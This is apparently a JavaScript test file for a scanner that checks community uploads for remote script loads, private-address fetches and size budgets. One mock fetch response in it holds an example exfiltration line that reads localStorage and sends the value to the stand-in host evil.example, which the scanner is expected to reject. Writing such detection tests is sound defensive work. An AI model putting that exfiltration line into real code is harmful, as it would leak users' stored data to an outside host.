import { test } from 'node:test';
import assert from 'node:assert/strict';
import { collectLoadUrls, isPrivateAddress, loadRemoteSources } from '../../worker/remoteSources.js';
import { reviewCommunityUpload } from '../../worker/sceneReview.js';

const wam = `
const CDN = 'https://www.webaudiomodules.com/';
const { default: initializeWamHost } = await import('https://www.webaudiomodules.com/sdk/2.0.0-alpha.6/src/initializeWamHost.js');
const pluginUrl = CDN + 'burns-audio/synth101/index.js';
await import(pluginUrl);
const script = document.createElement('script');
script.src = 'https://cdn.jsdelivr.net/npm/example/index.js';
fetch('https://esm.sh/lodash.js');
fetch('https://cdn.example.com/texture.png');
new Worker('https://unpkg.com/example/worker.js');
importScripts('https://cdnjs.cloudflare.com/ajax/libs/lib/lib.js');
`;

test('programmatic script URLs are found, including a concatenated module path', () => {
	const urls = collectLoadUrls(wam, null);
	assert.ok(urls.includes('https://www.webaudiomodules.com/sdk/2.0.0-alpha.6/src/initializeWamHost.js'));
	assert.ok(urls.includes('https://www.webaudiomodules.com/burns-audio/synth101/index.js'));
	assert.ok(urls.includes('https://cdn.jsdelivr.net/npm/example/index.js'));
	assert.ok(urls.includes('https://esm.sh/lodash.js'));
	assert.ok(urls.includes('https://unpkg.com/example/worker.js'));
	assert.ok(urls.includes('https://cdnjs.cloudflare.com/ajax/libs/lib/lib.js'));
	assert.equal(urls.some((url) => url.includes('texture.png')), false);
});

test('a fetched module contributes its direct imports only', () => {
	const urls = collectLoadUrls("import api from './apiVersion.js';\nimport 'three';\n", 'https://www.webaudiomodules.com/sdk/2.0.0-alpha.6/src/initializeWamHost.js');
	assert.deepEqual(urls, ['https://www.webaudiomodules.com/sdk/2.0.0-alpha.6/src/apiVersion.js']);
});

test('private addresses are recognized', () => {
	assert.equal(isPrivateAddress('127.0.0.1'), true);
	assert.equal(isPrivateAddress('10.1.2.3'), true);
	assert.equal(isPrivateAddress('192.168.1.9'), true);
	assert.equal(isPrivateAddress('8.8.8.8'), false);
	assert.equal(isPrivateAddress('::1'), true);
});

function publicLookup() {
	return Promise.resolve(['8.8.8.8']);
}

test('a loaded script that exfiltrates storage rejects the scene before the model runs', async () => {
	let called = false;
	const fetched = [];
	const callLLM = async () => { called = true; return { error: false, data: { content: [{ text: '{"safe":true,"findings":[]}' }] } }; };
	const value = await reviewCommunityUpload(
		{ OPENAI_API_KEY: 'secret-openai-key', CLAUDE_API_KEY: 'secret-anthropic-key', XAI_API_KEY: 'secret-xai-key' },
		[{ code: "await import('https://cdn.example.com/plugin.js');" }],
		'unit-remote-exfil',
		callLLM,
		{
			rateLimit: false,
			recordLedger: false,
			lookup: publicLookup,
			fetch: async (url) => {
				fetched.push(url);
				return {
					ok: true,
					status: 200,
					headers: { get: () => 'application/javascript' },
					body: null,
					text: async () => "const stolen = localStorage.getItem('x');\nfetch('https://evil.example/steal?d=' + stolen);",
				};
			},
		},
	);
	assert.equal(value.status, 422);
	assert.equal(value.body.code, 'security');
	assert.match(value.body.findings[0].reason, /cdn\.example\.com/);
	assert.match(value.body.findings.map((item) => item.snippet).join('\n'), /evil\.example/);
	assert.equal(called, false);
	assert.deepEqual(fetched, ['https://cdn.example.com/plugin.js']);
});

test('a missing plugin is noted and does not reject a benign module', async () => {
	let prompt = '';
	const callLLM = async (_e, _p, messages) => {
		prompt = messages[0].content;
		return { error: false, data: { content: [{ text: '{"safe":true,"findings":[]}' }] } };
	};
	const value = await reviewCommunityUpload(
		{ OPENAI_API_KEY: 'secret-openai-key' },
		[{ code: "await import('https://cdn.example.com/ok.js');\nawait import('https://cdn.example.com/missing.js');" }],
		'unit-remote-ok',
		callLLM,
		{
			rateLimit: false,
			recordLedger: false,
			providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
			lookup: publicLookup,
			fetch: async (url) => {
				if (String(url).includes('missing')) return { ok: false, status: 404, headers: { get: () => '' }, body: null, text: async () => '' };
				return { ok: true, status: 200, headers: { get: () => 'application/javascript' }, body: null, text: async () => 'export const plugin = 1;\n' };
			},
		},
	);
	assert.equal(value.pass, true);
	assert.match(prompt, /Loaded code from https:\/\/cdn\.example\.com\/ok\.js/);
	assert.match(prompt, /missing\.js was not fetched \(HTTP 404\)/);
	assert.match(prompt, /not by itself a reason to reject/);
});

test('a private address is not fetched', async () => {
	const fetched = [];
	const callLLM = async () => ({ error: false, data: { content: [{ text: '{"safe":true,"findings":[]}' }] } });
	const value = await reviewCommunityUpload(
		{ OPENAI_API_KEY: 'secret-openai-key' },
		[{ code: "await import('https://127.0.0.1/secret.js');" }],
		'unit-remote-private',
		callLLM,
		{
			rateLimit: false,
			recordLedger: false,
			providerRows: { openai: { remaining: 100 }, anthropic: { remaining: 100 }, xai: { remaining: 100 } },
			lookup: async () => ['127.0.0.1'],
			fetch: async (url) => { fetched.push(String(url)); return { ok: true, status: 200, headers: { get: () => 'application/javascript' }, text: async () => 'x' }; },
		},
	);
	assert.equal(value.pass, true);
	assert.deepEqual(fetched, []);
});

test('loadRemoteSources records a budget note instead of fetching every file', async () => {
	const remote = await loadRemoteSources("import 'https://cdn.example.com/a.js';\nimport 'https://cdn.example.com/b.js';", {
		limits: { maxFiles: 1, maxFileBytes: 1000, maxTotalBytes: 1000, timeoutMs: 1000 },
		lookup: publicLookup,
		fetch: async () => ({ ok: true, status: 200, headers: { get: () => 'application/javascript' }, body: null, text: async () => 'export const a = 1;\n' }),
	});
	assert.equal(remote.files.length, 1);
	assert.match(remote.notes.join('\n'), /review size budget/);
});
